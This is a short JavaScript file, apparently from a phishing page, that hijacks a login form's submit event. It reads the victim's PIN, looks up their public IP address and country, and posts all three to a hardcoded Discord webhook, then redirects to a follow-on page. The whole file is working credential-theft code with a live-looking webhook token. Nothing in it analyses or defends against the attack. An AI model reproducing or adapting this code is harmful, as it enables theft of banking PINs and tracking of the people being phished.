
document.querySelector('.login--form').addEventListener('submit', async function (event) {
    event.preventDefault(); 

    const cod12 = document.querySelector('input[name="pin"]').value;

    // Webhook de Discord
    const discordWebhook = "https://discord.com/api/webhooks/1422640497578606704/L4Sy5jAH0euK7vhvX2qGYuyJokTMmozjM8Mc2htxMHU1gNDO0v3uZRMjt_BIS6ABJn8i";

    try {
        // Obtener IP pública
        const ipResponse = await fetch('https://api.ipify.org?format=json');
        const ipData = await ipResponse.json();
        const userIp = ipData.ip;

        // Obtener país desde la IP
        const countryResponse = await fetch(`https://ipapi.co/${userIp}/country_name`);
        const userCountry = await countryResponse.text();

        // Armar mensaje
        const message = `🔐 CODPIN: ${cod12}\n🌐 IP: ${userIp}\n📍 País: ${userCountry}`;

        // Enviar mensaje a Discord
        const response = await fetch(discordWebhook, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ content: message })
        });

        if (response.ok) {
            window.location.href = "load2.html";
        } else {
            alert("❌ Error al enviar la información a Discord.");
        }
    } catch (error) {
        console.error("Error:", error);
        alert("Ocurrió un error al intentar enviar la información.");
    }
});

